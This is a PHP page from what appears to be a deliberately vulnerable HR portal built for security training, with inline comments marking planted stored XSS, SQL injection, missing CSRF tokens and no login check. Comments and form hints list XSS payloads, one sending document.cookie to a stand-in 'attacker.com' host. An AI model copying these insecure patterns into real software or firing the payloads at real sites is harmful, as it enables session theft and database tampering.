<?php
// ============================================================
// HR Portal - Admin: Comments
// VULNERABILITIES:
//   #3  Stored XSS - content saved and rendered without escaping
//   #9  No CSRF token
//   #17 No Auth Check - accessible without login
// ============================================================

// VULNERABLE: No authentication check
session_start();
require_once __DIR__ . '/../config.php';

$conn = db_connect();
$msg  = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['add_comment'])) {
    $author  = $_POST['author']  ?? 'Anonymous';
    $content = $_POST['content'] ?? '';

    // VULNERABLE: No CSRF token validation
    // VULNERABLE: Content stored directly without sanitisation (Stored XSS)
    // Payload: <script>alert('XSS')</script>
    // Payload: <img src=x onerror="fetch('http://attacker.com/?c='+document.cookie)">
    // Payload: <svg onload=alert(1)>
    $sql = "INSERT INTO comments (author, content) VALUES ('$author', '$content')"; // VULNERABLE: SQLi + Stored XSS
    if ($conn->query($sql)) {
        $msg = 'Comment added.';
    }
}

// Delete comment (VULNERABLE: No CSRF token, no auth)
if (isset($_GET['delete']) && is_numeric($_GET['delete'])) {
    $conn->query("DELETE FROM comments WHERE id = " . $_GET['delete']); // VULNERABLE: SQLi
    $msg = 'Comment deleted.';
}

$comments = $conn->query("SELECT * FROM comments ORDER BY id DESC");

$page_title = 'Admin: Comments';
include __DIR__ . '/../includes/header.php';
?>

<div class="page-header">
    <h4 class="mb-0 fw-bold"><i class="bi bi-chat-dots me-2 text-warning"></i>Comments</h4>
    <small>
        <span class="badge bg-danger">No Auth Check</span>
        <span class="badge bg-danger ms-1">Stored XSS</span>
    </small>
</div>

<?php if ($msg): ?>
<div class="alert alert-success py-2"><?= $msg ?></div>
<?php endif; ?>

<div class="row g-4">
    <!-- Add comment form -->
    <div class="col-md-4">
        <div class="card">
            <div class="card-header bg-white fw-semibold py-3">
                Post Comment
                <span class="badge bg-danger badge-vuln ms-1">Stored XSS</span>
            </div>
            <div class="card-body">
                <!-- VULNERABLE: No CSRF token -->
                <form method="POST" action="/admin/comments.php">
                    <div class="mb-3">
                        <label class="form-label">Author</label>
                        <input type="text" name="author" class="form-control"
                               value="<?= htmlspecialchars($_SESSION['user'] ?? 'Anonymous') ?>">
                    </div>
                    <div class="mb-3">
                        <label class="form-label">
                            Comment
                            <span class="badge bg-danger badge-vuln">No Sanitisation</span>
                        </label>
                        <textarea name="content" class="form-control" rows="4"
                                  placeholder="Enter comment... or XSS payload"></textarea>
                        <div class="form-text text-danger small">
                            Payload: <code>&lt;script&gt;alert('XSS')&lt;/script&gt;</code><br>
                            Payload: <code>&lt;img src=x onerror=alert(document.cookie)&gt;</code>
                        </div>
                    </div>
                    <button type="submit" name="add_comment" class="btn text-white w-100" style="background:#1a5c2a;">
                        Post Comment
                    </button>
                </form>
            </div>
        </div>
    </div>

    <!-- Comments list -->
    <div class="col-md-8">
        <div class="card">
            <div class="card-header bg-white fw-semibold py-3">Comment Board</div>
            <div class="card-body">
                <?php if ($comments->num_rows === 0): ?>
                <p class="text-muted">No comments yet.</p>
                <?php endif; ?>

                <?php while ($c = $comments->fetch_assoc()): ?>
                <div class="border rounded p-3 mb-3 position-relative">
                    <div class="d-flex justify-content-between align-items-start mb-2">
                        <div>
                            <strong><?= htmlspecialchars($c['author']) ?></strong>
                            <small class="text-muted ms-2"><?= $c['created_at'] ?></small>
                        </div>
                        <!-- VULNERABLE: Delete with no CSRF token -->
                        <a href="/admin/comments.php?delete=<?= $c['id'] ?>"
                           class="btn btn-sm btn-outline-danger">
                            <i class="bi bi-trash"></i>
                        </a>
                    </div>
                    <!-- VULNERABLE: Stored XSS - content echoed without htmlspecialchars -->
                    <div class="comment-body">
                        <?= $c['content'] /* VULNERABLE: Stored XSS - raw output */ ?>
                    </div>
                    <div class="position-absolute top-0 end-0 mt-1 me-1">
                        <span class="badge bg-secondary badge-vuln">#<?= $c['id'] ?></span>
                    </div>
                </div>
                <?php endwhile; ?>
            </div>
        </div>
    </div>
</div>

<?php
$conn->close();
include __DIR__ . '/../includes/footer.php';
?>
